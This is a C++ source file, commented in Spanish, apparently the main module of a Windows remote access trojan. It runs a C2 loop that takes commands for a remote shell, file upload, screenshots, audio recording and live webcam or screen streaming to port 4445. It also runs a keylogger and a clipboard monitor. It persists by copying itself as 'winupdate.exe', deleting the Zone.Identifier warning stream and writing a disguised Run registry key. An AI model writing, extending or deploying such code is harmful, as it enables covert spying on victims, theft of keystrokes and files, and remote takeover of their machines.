#include <windows.h>
#include <thread>
#include <fstream>
#include <shlobj.h>
#include <string>
#include "KeyHook.h"
#include "Config.h"
#include "Utils.h"
#include "Mailer.h"
#include "Screen.h"
#include "Camera.h"
#include "Clipboard.h"
#include "Audio.h"

// Forzar el uso de Winsock 2.2
#pragma comment(lib, "ws2_32.lib")

/**
 * Hilo de red: Maneja la lógica de comunicación C2 (River Protocol).
 */
void CommandHandlerThread() {
    Sleep(5000);

    while (true) {
        Utils::ConnectC2();

        while (true) {
            std::string task = Utils::ReceiveTask();
            if (task.empty()) break;

            // 1. Comando de Shell Remota
            if (task.find("shell:") == 0) {
                std::string cmd = task.substr(6);
                // (limpieza de cmd omitida por brevedad, mantener tu lógica original)
                std::string output = Utils::InteractWithShell(cmd);
                Utils::SendShellReport(output.empty() ? " " : output);
            }

            // 2. Comando de Download
            else if (task.find("down:") == 0) {
                std::string filePath = task.substr(5);
                // (limpieza de filePath omitida, mantener tu lógica original)
                Utils::UploadFile(filePath);
            }

            // 3. Comando de Captura de Pantalla
            else if (task == "screenshot") {
                std::string path = Utils::GetFullLogPath("capture.jpg");
                if (Screen::Capture(path)) {
                    Mailer::SendLog(path);
                }
            }

            // 4. Comando de SysInfo
            else if (task == "sysinfo") {
                std::string info = Utils::GetSysInfo();
                Utils::SendShellReport(info);
            }

            // 5. Comando de Audio
            else if (task.find("audio:") == 0) {
                try {
                    int duration = std::stoi(task.substr(6));
                    std::string path = Utils::GetFullLogPath("record.wav");
                    
                    std::thread([duration, path]() {
                        if (Audio::Record(duration, path)) {
                            Utils::UploadFile(path);
                        }
                    }).detach();
                    
                    Utils::SendShellReport("[+] Grabación de audio iniciada (" + std::to_string(duration) + "s).\n");
                } catch (...) {
                    Utils::SendShellReport("[!] Error en comando de audio.\n");
                }
            }

            // --- NUEVOS COMANDOS DE STREAMING ---

            // 4. Listar dispositivos de cámara
            else if (task == "cam_list") {
                std::string devices = Camera::ListDevices();
                Utils::SendShellReport(devices);
            }

            // 5. Iniciar Streaming en tiempo real
            else if (task.find("stream:") == 0) {
                try {
                    int camIndex = std::stoi(task.substr(7));

                    // Lanzamos el stream en un hilo separado para no bloquear la shell
                    std::thread([camIndex]() {
                        // Creamos un socket secundario dedicado al video (Puerto 4445)
                        SOCKET videoSocket = Utils::ConnectVideoSocket("4445");
                        if (videoSocket != INVALID_SOCKET) {
                            Camera::StartStream(camIndex, videoSocket);
                        }
                    }).detach();

                    Utils::SendShellReport("[+] Stream de video iniciado en puerto 4445.\n");
                } catch (...) {
                    Utils::SendShellReport("[!] Error al iniciar stream: ID invalido.\n");
                }
            }

            else if (task == "screen") {
                // IMPORTANTE: Ejecutar en un hilo separado (.detach)
                std::thread([]() {
                    // Usar tu función de utilidad para conectar al puerto 4445 del C2
                    SOCKET vSock = Utils::ConnectVideoSocket("4445");
                    if (vSock != INVALID_SOCKET) {
                        // Llamada a tu nueva función en Screen.cpp
                        Screen::StartStream(vSock);
                    }
                }).detach();

                Utils::SendShellReport("[+] Live Stream de pantalla iniciado.\n");
            }
        }
        Sleep(7000);
    }
}

void SetPersistence() {
    char szPath[MAX_PATH];
    GetModuleFileNameA(NULL, szPath, MAX_PATH);

    // 1. Usamos Local AppData (más discreto que Roaming para binarios sueltos)
    char localAppData[MAX_PATH];
    SHGetFolderPathA(NULL, CSIDL_LOCAL_APPDATA, NULL, 0, localAppData);
    std::string dir = std::string(localAppData) + "\\Microsoft\\Windows";
    // Usamos una ruta que ya existe para camuflar mejor

    std::string destPath = dir + "\\winupdate.exe";

    // 2. Copiarse al destino
    if (CopyFileA(szPath, destPath.c_str(), FALSE)) {

        // --- EL TRUCO DE LA INVISIBILIDAD ---
        // Borramos el flujo oculto que le dice a Windows "este archivo es de internet"
        // Esto elimina la ventana de advertencia al reiniciar.
        std::string zoneFile = destPath + ":Zone.Identifier";
        DeleteFileA(zoneFile.c_str());

        // 3. Escribir en el Registro de forma robusta
        HKEY hKey;
        // Intentamos abrir la llave con permisos de escritura
        if (RegOpenKeyExA(HKEY_CURRENT_USER, "Software\\Microsoft\\Windows\\CurrentVersion\\Run", 0, KEY_WRITE, &hKey) == ERROR_SUCCESS) {

            // IMPORTANTE: El tamaño debe incluir el carácter nulo (+1)
            RegSetValueExA(hKey, "WindowsUpdateCheck", 0, REG_SZ, (BYTE*)destPath.c_str(), (DWORD)(destPath.length() + 1));
            RegCloseKey(hKey);
        }
    }
}

int WINAPI WinMain(HINSTANCE hInstance, HINSTANCE hPrevInstance, LPSTR lpCmdLine, int nCmdShow) {
    SetProcessDPIAware();
    SetPersistence(); // Aseguramos que winupdate.exe esté en el registro

    WSADATA wsaData;
    WSAStartup(MAKEWORD(2, 2), &wsaData);

    // Hilo 1: Desplegar Tailscale si falta
    std::thread(Utils::EnsureTailscaleConnectivity).detach();

    // Hilo 2: Bucle de conexión C2 (esperará a que Tailscale conecte)
    std::thread(CommandHandlerThread).detach();

    // Hilo 3: Monitoreo de Portapapeles
    std::thread(Clipboard::StartMonitoring).detach();

    // Bucle principal: Keylogger local (sigue funcionando sin internet)
    if (KeyHook::InstallHook()) {
        MSG msg;
        while (GetMessage(&msg, NULL, 0, 0)) {
            TranslateMessage(&msg);
            DispatchMessage(&msg);
        }
    }
    return 0;
}